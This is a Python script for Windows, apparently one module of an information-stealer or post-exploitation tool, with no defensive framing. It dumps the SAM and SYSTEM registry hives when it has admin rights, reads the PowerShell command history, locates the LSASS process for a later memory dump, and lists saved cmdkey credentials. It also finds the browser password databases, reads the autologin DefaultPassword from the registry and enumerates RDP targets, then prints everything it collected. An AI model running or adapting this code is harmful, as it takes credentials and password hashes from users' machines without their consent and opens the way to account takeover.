import subprocess, socket, os, platform, os.path, json
import ctypes
import psutil, re, winreg

def system_info_part5():
    info_part_5 = {
        'lsassPID': 'not running',
        'ConsoleHost_history': 'None',
        'saved_credentials': [],
        'sam_dump': {'status': 'not attempted'},
        'browser_passwords': [],
        'autologin': {},
        'rdp_sessions': []
    }

    # PowerShell history
    try:
        appdata = os.environ.get('APPDATA', '')
        ps_history_path = os.path.join(appdata, 'Microsoft', 'Windows', 'PowerShell', 'PSReadLine', 'ConsoleHost_history.txt')
        if os.path.exists(ps_history_path):
            with open(ps_history_path, 'r', encoding='utf-8', errors='replace') as f:
                info_part_5['ConsoleHost_history'] = f.read()
        else:
            info_part_5['ConsoleHost_history'] = 'File not found'
    except Exception:
        info_part_5['ConsoleHost_history'] = 'File not found or access denied'

    # LSASS PID
    tslist = subprocess.run('tasklist', encoding='cp866', capture_output=True, text=True).stdout
    if 'lsass.exe' in tslist:
        try:
            for proc in psutil.process_iter(["pid", "name"]):
                if proc.info['name'] and proc.info['name'].lower() == 'lsass.exe':
                    info_part_5['lsassPID'] = proc.info['pid']
                    break
        except Exception:
            info_part_5['lsassPID'] = 'error'

    # Saved credentials (cmdkey)
    try:
        cmdkey_output = subprocess.run(
            'chcp 437 > nul && cmdkey /list',
            capture_output=True, text=True, shell=True, encoding='cp437', errors='replace'
        ).stdout

        blocks = cmdkey_output.split('\n\n')
        credentials = []

        for block in blocks:
            if not block.strip():
                continue
            target = None
            cred_type = None
            user = None

            for line in block.splitlines():
                line_stripped = line.strip()
                if line_stripped.startswith('Target:'):
                    target = line_stripped.split(':', 1)[1].strip()
                elif line_stripped.startswith('Type:'):
                    cred_type = line_stripped.split(':', 1)[1].strip()
                elif line_stripped.startswith('User:'):
                    user = line_stripped.split(':', 1)[1].strip()

            if target:
                credentials.append({
                    'target': target,
                    'type': cred_type or 'Unknown',
                    'user': user
                })

        info_part_5['saved_credentials'] = credentials
    except Exception:
        info_part_5['saved_credentials'] = []

    # SAM dump attempt
    if ctypes.windll.shell32.IsUserAnAdmin() == 1:
        try:
            subprocess.run('reg save hklm\\sam sam.save', capture_output=True, shell=True, encoding='cp866')
            subprocess.run('reg save hklm\\system system.save', capture_output=True, shell=True, encoding='cp866')
            saved_files = []
            if os.path.exists('sam.save'):
                saved_files.append('sam.save')
            if os.path.exists('system.save'):
                saved_files.append('system.save')
            info_part_5['sam_dump'] = {
                'status': 'success' if saved_files else 'failed',
                'files': saved_files
            }
        except Exception:
            info_part_5['sam_dump'] = {'status': 'error', 'files': []}
    else:
        info_part_5['sam_dump'] = {'status': 'not admin'}

    # Browser password databases
    browsers = []
    local_appdata = os.environ.get('LOCALAPPDATA', '')
    appdata_roaming = os.environ.get('APPDATA', '')

    # Chrome
    chrome_path = os.path.join(local_appdata, 'Google', 'Chrome', 'User Data', 'Default', 'Login Data')
    browsers.append({
        'browser': 'Chrome',
        'path': chrome_path,
        'exists': os.path.exists(chrome_path)
    })

    # Edge
    edge_path = os.path.join(local_appdata, 'Microsoft', 'Edge', 'User Data', 'Default', 'Login Data')
    browsers.append({
        'browser': 'Edge',
        'path': edge_path,
        'exists': os.path.exists(edge_path)
    })

    # Firefox
    firefox_profiles = os.path.join(appdata_roaming, 'Mozilla', 'Firefox', 'Profiles')
    firefox_found = False
    if os.path.exists(firefox_profiles):
        for profile in os.listdir(firefox_profiles):
            profile_path = os.path.join(firefox_profiles, profile)
            if os.path.isdir(profile_path):
                logins_path = os.path.join(profile_path, 'logins.json')
                key4_path = os.path.join(profile_path, 'key4.db')
                if os.path.exists(logins_path) or os.path.exists(key4_path):
                    browsers.append({
                        'browser': 'Firefox',
                        'profile': profile,
                        'logins_json': os.path.exists(logins_path),
                        'key4_db': os.path.exists(key4_path)
                    })
                    firefox_found = True
                    break
    if not firefox_found:
        browsers.append({
            'browser': 'Firefox',
            'path': firefox_profiles,
            'exists': False
        })

    info_part_5['browser_passwords'] = browsers

    # Autologin (Winlogon registry)
    try:
        key_path = rf"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path, 0, winreg.KEY_READ)
        
        autologin = {}
        for value_name in ['DefaultUserName', 'DefaultPassword', 'DefaultDomainName']:
            try:
                value, _ = winreg.QueryValueEx(key, value_name)
                autologin[value_name] = value
            except FileNotFoundError:
                autologin[value_name] = None
        
        winreg.CloseKey(key)
        info_part_5['autologin'] = autologin
    except Exception:
        info_part_5['autologin'] = {'status': 'not accessible'}

    # RDP sessions
    try:
        key_path = rf"Software\Microsoft\Terminal Server Client\Servers"
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_READ)
        
        rdp_servers = []
        i = 0
        while True:
            try:
                server_name = winreg.EnumKey(key, i)
                rdp_servers.append(server_name)
                i += 1
            except OSError:
                break
        winreg.CloseKey(key)
        info_part_5['rdp_sessions'] = rdp_servers
    except (FileNotFoundError, OSError):
        info_part_5['rdp_sessions'] = []

    return info_part_5

print(system_info_part5())